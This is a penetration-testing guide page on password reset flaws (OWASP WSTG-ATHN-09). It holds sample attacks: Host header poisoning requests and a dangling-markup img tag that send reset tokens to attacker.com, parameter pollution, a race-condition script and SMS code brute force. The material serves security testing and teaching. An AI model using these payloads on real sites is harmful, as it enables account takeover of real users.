# Password Reset Flaws

> **OWASP Mapping:** WSTG-ATHN-09 — Testing for Weak Password Change or Reset Functionalities
> **OWASP Top 10:** A07:2021 — Identification and Authentication Failures
> **CWE:** CWE-640
> **Detection Risk:** Low
> **Impact Risk:** High

---

## Strategic Overview

Password reset functionality is one of the most consequential attack surfaces in web applications. It represents an alternative authentication path -- one that frequently receives less security scrutiny than the primary login flow. A flawed reset mechanism provides direct account takeover capability, often without triggering the monitoring that surrounds login-based attacks.

The detection risk is low because password resets are normal user behavior, and most monitoring systems treat reset requests as benign. Attackers who identify token predictability, host header poisoning, or race conditions can escalate a single vulnerability into full account compromise without generating the alert volume associated with brute force attacks.

---

## Technical Deep-Dive

### Reset Token Predictability Analysis

The security of token-based password reset hinges entirely on token entropy and unpredictability. Weak token generation patterns include:

**Sequential or Time-Based Tokens**

```
Token at 14:30:01 -> abc123001
Token at 14:30:02 -> abc123002
Token at 14:30:03 -> abc123003
```

Request multiple reset tokens in rapid succession and compare their values. Look for:
- Incrementing numeric portions
- Timestamp-derived segments (Unix epoch, milliseconds)
- Base64-encoded predictable data (decode and inspect)
- UUIDs v1 (time-based, partially predictable) vs v4 (random)

**Burp Sequencer Analysis**

1. Capture the reset response containing the token
2. Send to Sequencer and define the token location
3. Configure live capture to collect 10,000+ tokens
4. Run analysis -- Sequencer provides bit-level entropy assessment
5. Effective entropy below 64 bits indicates weakness
6. Check for character set limitations (hex-only, numeric-only)

**Token Structure Decoding**

```python
import base64, json

# Decode Base64 token
token = "eyJ1c2VyIjoiYWRtaW4iLCJ0aW1lIjoxNzA5MDAwMDAwfQ=="
decoded = base64.b64decode(token)
print(decoded)
# b'{"user":"admin","time":1709000000}'
# Predictable: contains username and timestamp
```

If the decoded token contains user-identifiable data, forge tokens for target accounts by substituting the username or ID and adjusting the timestamp.

### Token Reuse and Expiration Testing

**Reuse After Password Change**

1. Request a password reset and capture the token
2. Use the token to reset the password successfully
3. Attempt to use the same token again -- it should be invalidated
4. If the token works a second time, the application fails to invalidate used tokens

**Expiration Testing**

1. Request a reset token and note the time
2. Wait progressively longer intervals before using it (15min, 1hr, 24hr)
3. Determine the expiration window
4. Tokens valid beyond 1 hour represent elevated risk; tokens valid beyond 24 hours are critical

**Multiple Token Validity**

1. Request a reset for the same account 3 times, collecting all tokens
2. Attempt to use the oldest token -- it should be invalidated by newer requests
3. If all three tokens remain valid simultaneously, the application allows token stockpiling

### Account Takeover via Host Header Poisoning

This is one of the most impactful password reset vulnerabilities. When an application uses the Host header to construct reset URLs, an attacker can redirect the reset link to an attacker-controlled domain.

**Attack Flow:**

```
1. Attacker requests password reset for victim@target.com
2. Attacker modifies the Host header in the reset request:

POST /forgot-password HTTP/1.1
Host: attacker.com          <-- Poisoned header
Content-Type: application/x-www-form-urlencoded

email=victim@target.com

3. Application generates reset email using Host header:
   "Click here to reset: https://attacker.com/reset?token=abc123"

4. Victim clicks the link, sending the token to attacker's server
5. Attacker uses the captured token on the real application
```

**Header Variations to Test:**

```http
Host: attacker.com
Host: target.com
X-Forwarded-Host: attacker.com

Host: target.com
X-Forwarded-Host: attacker.com
X-Forwarded-Server: attacker.com

Host: attacker.com:443@target.com
Host: target.com.attacker.com
```

Some applications only use certain headers for URL construction. Test all variations.

**Burp Repeater Workflow:**

1. Capture the password reset POST request
2. Send to Repeater
3. Modify the Host header to your Burp Collaborator URL
4. Send the request
5. Check Collaborator for incoming requests containing the reset token
6. If the reset email arrives with the poisoned URL, the vulnerability is confirmed

### Password Reset Poisoning via Dangling Markup

When an application reflects user-controlled input into the reset email HTML without proper encoding, dangling markup injection can exfiltrate the reset token:

```html
<!-- Normal reset email -->
<p>Hello user,</p>
<p>Reset your password: <a href="https://target.com/reset?token=SECRET">Click here</a></p>

<!-- Injected via username or display name field -->
<p>Hello <img src="https://attacker.com/steal?data=,</p>
<p>Reset your password: <a href="https://target.com/reset?token=SECRET">Click here</a></p>
```

The unclosed `src` attribute in the `<img>` tag causes the HTML parser to consume subsequent content (including the reset token) as part of the attribute value, sending it to the attacker's server.

**Testing Steps:**
1. Register an account with a display name containing dangling markup
2. Request a password reset
3. Inspect the raw email source for markup injection
4. If the injected tag is rendered, the subsequent token data may be exfiltrated

### Reset Flow Race Conditions

Race conditions in password reset can allow:

**Token Generation Race**

```
Thread 1: POST /reset (email=victim@target.com) -> Token A generated
Thread 2: POST /reset (email=attacker@attacker.com) -> Token B generated

If token generation uses a shared counter or timestamp:
Token A == Token B (or Token B = Token A + 1)
```

**Concurrent Reset and Login Race**

```
Thread 1: POST /reset-password (token=valid&new_password=attacker_pw)
Thread 2: POST /login (email=victim&password=old_password)

Race window: victim might still be logged in with old session
while password has changed
```

**Burp Turbo Intruder for Race Testing:**

```python
def queueRequests(target, wordlists):
    engine = RequestEngine(endpoint=target.endpoint,
                          concurrentConnections=20,
                          requestsPerConnection=1,
                          pipeline=False)

    # Send 20 simultaneous reset requests
    for i in range(20):
        engine.queue(target.req, gate='race1')

    engine.openGate('race1')

def handleResponse(req, interesting):
    table.add(req)
```

### Security Question Bypass

Legacy applications still use security questions as a reset mechanism:

- **Common answer guessing:** "What city were you born in?" has limited answer space
- **Answer enumeration:** If the application reveals whether the answer is wrong (vs wrong question), iterate through common answers
- **Case sensitivity testing:** Try lowercase, uppercase, and title case variations
- **Social media OSINT:** Answers to common security questions are frequently available on social media profiles
- **Empty answer submission:** Some implementations accept blank answers
- **Question ID manipulation:** Change the question parameter to a different (easier) question while keeping the same account context

### Email-Based vs SMS-Based Reset Weaknesses

**Email-Based:**
- Host header poisoning (covered above)
- Email interception on unencrypted connections
- Webmail account compromise chains (compromise email -> reset all services)
- Email forwarding rule persistence

**SMS-Based:**
- Limited code space (typically 4-6 digits)
- SIM swapping (social engineering the carrier)
- SS7 protocol interception (nation-state level)
- Voicemail-based code retrieval (default voicemail PINs)
- Code brute force if no rate limiting (10,000 combinations for 4-digit)

**Testing SMS Code Robustness:**

```
1. Request SMS reset code
2. Attempt rapid submission of codes (0000-9999)
3. Check for:
   - Rate limiting after N attempts
   - Code expiration on failed attempts
   - Account lockout after excessive failures
   - Code length and character set
```

### Additional Attack Vectors

**Password Reset via API vs Web Interface**

Applications with both web and API interfaces may have inconsistent security:

```http
# Web interface: enforces CAPTCHA and rate limiting
POST /forgot-password HTTP/1.1
Content-Type: application/x-www-form-urlencoded
email=victim@target.com&captcha=solved

# API endpoint: no CAPTCHA, no rate limiting
POST /api/v1/auth/forgot-password HTTP/1.1
Content-Type: application/json
{"email": "victim@target.com"}
```

**Parameter Pollution**

```http
# Test if the application sends reset to attacker while generating token for victim
POST /forgot-password HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=victim@target.com&email=attacker@attacker.com
```

Some backend frameworks take the first parameter, others take the last, and some concatenate them. The email delivery system may use a different parameter than the token generation system.

**Token in Referer Header Leakage**

If the reset page loads external resources (analytics, CDN, tracking pixels), the reset token in the URL may leak via the Referer header:

```
GET /reset?token=SECRET_TOKEN HTTP/1.1

-> Browser loads external image:
GET /pixel.gif HTTP/1.1
Host: analytics.external.com
Referer: https://target.com/reset?token=SECRET_TOKEN
```

Check the reset page for external resource loads and whether `Referrer-Policy` headers are set.

---

## Detection & Mitigation Awareness

Defenders monitor for:
- Multiple reset requests for the same account in a short window
- Reset requests from unusual geographic locations
- Host header anomalies in reset requests
- Reset token usage from different IPs than the request origin
- Unusual patterns in security question answer attempts

**Testing considerations:**
- Use dedicated test accounts to avoid disrupting real users
- Document token expiration windows for the report
- Note whether used tokens are properly invalidated
- Test on staging environments when possible for race condition testing

---

## Cross-References

- [Token Predictability](../11-cryptography-and-tokens/token-predictability.md) -- Sequencer analysis methodology
- [Brute Force and Credential Stuffing](brute-force-and-credential-stuffing.md) -- Username enumeration feeds reset attacks
- [MFA Bypass](mfa-bypass.md) -- Reset flows may bypass MFA requirements
- [Session Management](session-management.md) -- Session invalidation after password reset

---

## References

- OWASP Testing Guide: WSTG-ATHN-09
- PortSwigger Research: Password Reset Poisoning via Host Header
- PortSwigger Research: Dangling Markup Injection
- CWE-640: Weak Password Recovery Mechanism for Forgotten Password
- James Kettle: Practical HTTP Host Header Attacks
- OWASP Forgot Password Cheat Sheet
